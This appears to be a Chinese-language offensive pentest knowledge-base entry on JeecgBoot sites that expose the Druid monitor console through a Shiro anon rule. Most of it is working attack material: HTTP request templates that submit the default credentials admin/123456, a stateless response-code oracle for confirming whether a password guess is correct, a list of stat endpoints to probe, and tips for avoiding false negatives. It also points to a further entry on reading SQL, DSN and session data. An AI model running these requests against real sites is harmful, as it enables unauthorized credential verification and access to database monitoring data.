# JeecgBoot /druid/**：Shiro anon 名单内的 Druid 出厂口令 + 无状态凭据 oracle

## 0. 适用与前置
- 目标：Spring Boot + Shiro 站点（JeecgBoot 类），nginx 把 `/jeecgboot/*` 反代到上游 contextPath `/jeecg-boot/*`
- 零账号 / 零 Cookie / 零 Token
- 全程 `curl -sk --noproxy '*'` 直连（走 mitm/平台代理会 302 变 200、Set-Cookie 丢失 → 典型假阴性）
- 只做默认/常见口令点验证，单入口 ≤50 发 / ≤5 分钟，命中即停

## 1. 为什么 /druid/** 值得单独打：Shiro anon 名单
JeecgBoot 的 ShiroConfig 常见写法（本实例第 133 行）：
```
/druid/** = anon
```
即 Druid 完全绕过全站 Shiro + JwtFilter 的 401「token为空!」门。行为特征：
- 其它业务路径零凭据 → 401 + 固定短 JSON
- `/druid/**` 零凭据 → 302 到 `<contextPath>/druid/login.html`（**Druid servlet 自己的**登录跳转，不是全站门）

判据：看 302 的 Location。它拼的是上游 contextPath（例：`/jeecg-boot/druid/login.html`），而对外暴露前缀是 `/jeecgboot/...`；
两者不一致正是 "servlet 自己拼 contextPath" 的指纹，不是中间层伪造（直接用 Location 前缀去请求会得到 nginx 405）。

## 2. 无状态凭据 oracle（本条核心）
```
POST /jeecgboot/druid/submitLogin HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

loginUsername=admin&loginPassword=<guess>
```
- 错：`302 / 0B / Location: http://<HOST>/jeecg-boot/druid/login.html`
- 对：`200 / 0B`（**无 Set-Cookie、无 JSESSIONID、无响应体**）

关键：不是只有 submitLogin 有这语义。把同一对凭据投到**完全不存在的随机叶**也一样：
```
PUT /jeecgboot/druid/zzzrand<rand> HTTP/1.1
Content-Type: application/x-www-form-urlencoded

loginUsername=admin&loginPassword=123456
→ 200 / 0B        （错口令或无参 → 302）
```
即 Druid 对 `/druid/*` 下**每个请求**先处理登录参数；`200/0B` 的语义是「凭据被 servlet 受理」，不是「登录成功并建会话」。
所以即使全程拿不到 JSESSIONID，也能判定口令真假。

单变量证伪矩阵（不做就会被"语法短路"骗）：
| 变体 | 期望 |
|---|---|
| 仅改口令：1234567 / 123456789 / 123456a / 654321 / 000000 / admin / jeecg | 302 |
| 仅改用户名：Admin / ADMIN / administrator / root / 空 | 302 |
| 口令首尾空格 / 制表符 | 302 |
| 只给 loginUsername / 只给 loginPassword / 完全无参 / JSON Content-Type / 加垃圾参数 | 302 |

若上述任一也回 200，则 200 无意义（语法短路），本条结论作废。

## 3. 穿越登录层的决定性证据
```
GET /jeecgboot/druid/basic.json?loginUsername=admin&loginPassword=123456
→ 200 / {"ResultCode":-1,"Content":"Do not support this request, please contact with administrator."}
GET /jeecgboot/druid/basic.json      （不带凭据）
→ 302 → login.html
```
`ResultCode` 信封是 Druid ResourceServlet 原生输出 ⇒ 请求已穿过 login 判断、进入资源分发层。
同档复现：`sql.json` / `datasource.json` / `websession.json` / `weburi.json` / `webapp.json` / `spring.json` / `api.json` / `index.html` / `login.html` / 静态 js/css。

## 4. 数据面关面判定（最容易误判的一步）
本实例全部 stat 数据叶统一返回同一 93B 信封 ⇒ 部署层只放行登录语义、不放行 stat 数据接口。
- 正确凭据下**从不下发 JSESSIONID**（96 个响应头文件零命中），带 cookie jar 复读仍 302
- 排除「中间层剥离 cookie」：同站 Shiro 受保护叶确有 `Set-Cookie: rememberMe=deleteMe; Path=/jeecg-boot; ...` ⇒ 中间层是透传 Set-Cookie 的
- 结论：控制台默认口令可被匿名验真，但本实例取不到 SQL / DSN / 在线会话 ⇒ 定级 high（默认口令 + anon 暴露面），不是 critical

**别把 `{"ResultCode":-1,"Content":"Do not support this request..."}` 当成口令错误。** 判据是：所有 stat 叶是否同一档；以及 `basic.json` 是否已从 302 翻成 200。

## 5. 源码侧取证（有制品/配置读权限时）
```
datasource:
  druid:
    stat-view-servlet:
      enabled: true
      loginUsername: admin
      loginPassword: 123456
      allow:                 # 空 = 不限制来源 IP
```
配合 `server.servlet.context-path: /jeecg-boot` 解释 302 Location 前缀；`ShiroConfig`: `/druid/** = anon`。

## 6. 失败/假阴性清单
- context path 猜错 → 一律从 302 的 Location 取，不要硬拼
- 走代理 → 必须 `--noproxy '*'`
- 只 `-b` 不 `-c` → 会话没落盘，后续全 302
- 把 `200/0B` 当"登录成功" → 本形态本就无会话
- 把 `ResultCode:-1` 当"口令错" → 那是部署层拒绝
- 若 submitLogin 回纯文本 `success`(7B) / `error`(5B) 并下发 JSESSIONID → 那是可完整读监控的另一形态，
  见 kb `druid-submitlogin-default-cred-admin-123456-full-monitor-rea`（DSN/全量 SQL/weburi/websession 都能读）